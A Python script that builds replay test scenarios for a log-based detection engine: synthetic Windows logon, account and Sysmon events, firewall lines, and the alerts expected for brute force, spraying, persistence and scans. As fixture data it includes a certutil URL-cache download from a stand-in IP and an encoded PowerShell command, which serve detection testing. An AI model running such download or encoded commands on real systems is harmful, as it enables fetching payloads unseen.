import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SCENARIO_DIR = ROOT / "tests" / "replay" / "scenarios"
LOG_DIR = ROOT / "tests" / "replay" / "logs"
BASE_TIME = datetime(2026, 1, 15, 12, 0, tzinfo=timezone.utc)
HOST = "WIN-LAB01"
SCENARIO_NAMES = (
    "win_bruteforce",
    "win_spraying",
    "win_success_after_failures",
    "win_log_cleared",
    "win_scheduled_task",
    "win_persistence",
    "win_encoded_powershell",
    "win_certutil_download",
    "win_benign",
    "fw_port_scan",
    "fw_flood",
    "fw_benign",
)


def _time(offset_seconds):
    return (BASE_TIME + timedelta(seconds=offset_seconds)).isoformat(
        timespec="seconds"
    ).replace("+00:00", "Z")


def _windows_record(event_id, offset, event_data, *, channel="Security"):
    return {
        "Channel": channel,
        "EventID": event_id,
        "Computer": HOST,
        "TimeCreated": _time(offset),
        "EventData": event_data,
    }


def _windows_entry(offset, event_id, event_data, *, channel="Security", repeat=1):
    entry = {
        "source": "windows_security",
        "recv": _time(offset),
        "record": _windows_record(
            event_id,
            offset,
            event_data,
            channel=channel,
        ),
    }
    if repeat != 1:
        entry["repeat"] = repeat
    return entry


def _logon_data(user, logon_type, ip, **extra):
    return {
        "TargetUserName": user,
        "LogonType": str(logon_type),
        "IpAddress": ip,
        **extra,
    }


def _sysmon_entry(offset, user, image, command_line):
    return {
        "source": "sysmon",
        "recv": _time(offset),
        "record": {
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventID": 1,
            "Computer": HOST,
            "TimeCreated": _time(offset),
            "EventData": {
                "User": user,
                "Image": image,
                "CommandLine": command_line,
                "ParentImage": r"C:\Windows\explorer.exe",
                "ParentCommandLine": "explorer.exe",
                "IntegrityLevel": "Medium",
                "ProcessId": "4120",
            },
        },
    }


def _firewall_line(offset, source_ip, destination_ip, port, action="BLOCK"):
    return (
        f"{_time(offset)} {HOST} kernel: [UFW {action}] IN=eth0 OUT= "
        f"SRC={source_ip} DST={destination_ip} LEN=60 TOS=0x00 "
        f"PREC=0x00 TTL=64 ID=1 PROTO=TCP SPT=54000 DPT={port} "
        "WINDOW=64240 RES=0 SYN URGP=0"
    )


def _firewall_entry(offset, source_ip, port, action="BLOCK", repeat=1):
    entry = {
        "source": "firewall",
        "line": _firewall_line(
            offset,
            source_ip,
            "203.0.113.10",
            port,
            action,
        ),
    }
    if repeat != 1:
        entry["repeat"] = repeat
    return entry


def _scenario(name, description, entries, expected):
    return {
        "format": "mixed",
        "name": name,
        "description": description,
        "log": f"{name}.jsonl",
        "expect_alerts": [
            {"rule_id": rule_id, "group_key": group_key}
            for rule_id, group_key in expected
        ],
    }, entries


def build_scenarios():
    scenarios = {}
    scenarios["win_bruteforce"] = _scenario(
        "win_bruteforce",
        "Eight failed logons for one account from one address.",
        [
            _windows_entry(
                7,
                4625,
                _logon_data(
                    "labuser",
                    3,
                    "203.0.113.60",
                    Status="0xc000006d",
                    SubStatus="0xc000006a",
                ),
                repeat=8,
            )
        ],
        [("WIN-001", "host_or_device=WIN-LAB01,user=labuser")],
    )

    spray_users = (
        "labuser",
        "labadmin",
        "alice",
        "bob",
        "spray01",
        "spray02",
        "spray03",
    )
    scenarios["win_spraying"] = _scenario(
        "win_spraying",
        "Seven distinct accounts have one failed logon each from one address.",
        [
            _windows_entry(
                offset,
                4625,
                _logon_data(
                    user,
                    3,
                    "203.0.113.61",
                    Status="0xc000006d",
                ),
            )
            for offset, user in enumerate(spray_users, start=0)
        ],
        [("WIN-002", "src_ip=203.0.113.61")],
    )

    success_entries = [
        _windows_entry(
            5,
            4625,
            _logon_data(
                "alice",
                3,
                "203.0.113.62",
                Status="0xc000006d",
            ),
            repeat=6,
        ),
        _windows_entry(
            45,
            4624,
            _logon_data("alice", 3, "203.0.113.62"),
        ),
    ]
    scenarios["win_success_after_failures"] = _scenario(
        "win_success_after_failures",
        "Six failed logons are followed by a human logon success.",
        success_entries,
        [
            ("WIN-001", "host_or_device=WIN-LAB01,user=alice"),
            ("WIN-003", "host_or_device=WIN-LAB01,user=alice"),
        ],
    )
    scenarios["win_log_cleared"] = _scenario(
        "win_log_cleared",
        "The Security audit log is cleared.",
        [_windows_entry(0, 1102, {"SubjectUserName": "labadmin"})],
        [("WIN-004", "host_or_device=WIN-LAB01")],
    )
    scenarios["win_scheduled_task"] = _scenario(
        "win_scheduled_task",
        "A scheduled task is created by an administrator.",
        [
            _windows_entry(
                0,
                4698,
                {
                    "SubjectUserName": "labadmin",
                    "TaskName": r"\Maintenance\daily",
                    "TaskContent": "<Task>daily maintenance</Task>",
                },
            )
        ],
        [("WIN-005", "host_or_device=WIN-LAB01,user=labadmin")],
    )
    scenarios["win_persistence"] = _scenario(
        "win_persistence",
        "A new account is created and added to local Administrators.",
        [
            _windows_entry(
                0,
                4720,
                {
                    "TargetUserName": "svc_backup",
                    "SubjectUserName": "labadmin",
                },
            ),
            _windows_entry(
                30,
                4732,
                {
                    "MemberName": "svc_backup",
                    "MemberSid": "S-1-5-21-example-1001",
                    "TargetUserName": "Administrators",
                    "TargetSid": "S-1-5-32-544",
                    "SubjectUserName": "labadmin",
                },
            ),
        ],
        [
            ("WIN-006", "host_or_device=WIN-LAB01,user=svc_backup"),
            ("WIN-007", "host_or_device=WIN-LAB01,user=labadmin"),
        ],
    )
    scenarios["win_encoded_powershell"] = _scenario(
        "win_encoded_powershell",
        "A process starts PowerShell with an encoded command.",
        [
            _sysmon_entry(
                0,
                "labuser",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoProfile -EncodedCommand "
                "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAGcAcgBpAGQAJwA=",
            )
        ],
        [("WIN-008", "host_or_device=WIN-LAB01,user=labuser")],
    )
    scenarios["win_certutil_download"] = _scenario(
        "win_certutil_download",
        "A certutil process uses URL cache to retrieve a file.",
        [
            _sysmon_entry(
                0,
                "bob",
                r"C:\Windows\System32\certutil.exe",
                "certutil.exe -urlcache -f "
                "http://203.0.113.70/a.txt a.txt",
            )
        ],
        [("WIN-009", "host_or_device=WIN-LAB01,user=bob")],
    )

    benign_entries = [
        _windows_entry(
            0,
            4624,
            _logon_data("labuser", 5, "203.0.113.63"),
        ),
        _windows_entry(
            10,
            4624,
            _logon_data("SYSTEM", 2, "198.51.100.63"),
        ),
        _windows_entry(
            20,
            4624,
            _logon_data("WIN-LAB01$", 2, "198.51.100.64"),
        ),
        _windows_entry(
            30,
            4624,
            _logon_data("alice", 2, "203.0.113.64"),
        ),
        _windows_entry(
            40,
            4625,
            _logon_data("bob", 3, "198.51.100.65"),
        ),
        _windows_entry(
            50,
            4672,
            {"SubjectUserName": "labadmin"},
            repeat=2,
        ),
        _windows_entry(
            60,
            4688,
            {"SubjectUserName": "labadmin"},
        ),
        _windows_entry(
            70,
            1100,
            {"SubjectUserName": "labadmin"},
        ),
        _sysmon_entry(
            80,
            "alice",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoProfile -File C:\\scripts\\backup.ps1",
        ),
        _sysmon_entry(
            90,
            "bob",
            r"C:\Windows\System32\certutil.exe",
            r"certutil -hashfile C:\x.iso SHA256",
        ),
    ]
    scenarios["win_benign"] = _scenario(
        "win_benign",
        "Service and system logons, isolated failures, benign processes, "
        "and filtered event IDs.",
        benign_entries,
        [],
    )

    scenarios["fw_port_scan"] = _scenario(
        "fw_port_scan",
        "One source has blocked traffic to twenty-five distinct ports.",
        [
            {
                **_firewall_entry(0, "198.51.100.77", 1000),
                "ports": list(range(1000, 1025)),
            }
        ],
        [("FW-001", "src_ip=198.51.100.77")],
    )
    scenarios["fw_flood"] = _scenario(
        "fw_flood",
        "One source has high volume blocked traffic to three ports.",
        [
            _firewall_entry(
                3 * offset,
                "198.51.100.78",
                2000 + port_index,
                repeat=40,
            )
            for port_index, offset in enumerate((0, 1, 2))
        ],
        [("FW-002", "src_ip=198.51.100.78")],
    )
    benign_firewall_entries = []
    for index in range(6):
        benign_firewall_entries.append(
            _firewall_entry(
                index * 3600,
                f"198.51.100.{80 + index}",
                3000 + index,
            )
        )
    benign_firewall_entries.extend(
        [
            _firewall_entry(7 * 3600, "203.0.113.90", 80, action="ALLOW"),
            _firewall_entry(8 * 3600, "203.0.113.91", 443, action="ALLOW"),
        ]
    )
    scenarios["fw_benign"] = _scenario(
        "fw_benign",
        "Isolated blocked connections from separate sources and allowed traffic.",
        benign_firewall_entries,
        [],
    )
    return scenarios


def _scenario_yaml(scenario):
    lines = [
        "format: mixed",
        f"name: {scenario['name']}",
        f"description: {json.dumps(scenario['description'])}",
        f"log: {scenario['log']}",
        "expect_alerts:",
    ]
    if not scenario["expect_alerts"]:
        lines[-1] = "expect_alerts: []"
    else:
        for expected in scenario["expect_alerts"]:
            lines.extend(
                [
                    f"  - rule_id: {expected['rule_id']}",
                    f"    group_key: {json.dumps(expected['group_key'])}",
                ]
            )
    return "\n".join(lines) + "\n"


def generate_endpoint_scenarios():
    SCENARIO_DIR.mkdir(parents=True, exist_ok=True)
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    scenarios = build_scenarios()
    for scenario_name in SCENARIO_NAMES:
        scenario, records = scenarios[scenario_name]
        scenario_path = SCENARIO_DIR / f"{scenario_name}.yml"
        with scenario_path.open(
            "w",
            encoding="utf-8",
            newline="\n",
        ) as output:
            output.write(_scenario_yaml(scenario))
        log_path = LOG_DIR / f"{scenario_name}.jsonl"
        with log_path.open(
            "w",
            encoding="utf-8",
            newline="\n",
        ) as output:
            for record in records:
                output.write(
                    json.dumps(record, ensure_ascii=False, separators=(",", ":"))
                )
                output.write("\n")


if __name__ == "__main__":
    generate_endpoint_scenarios()
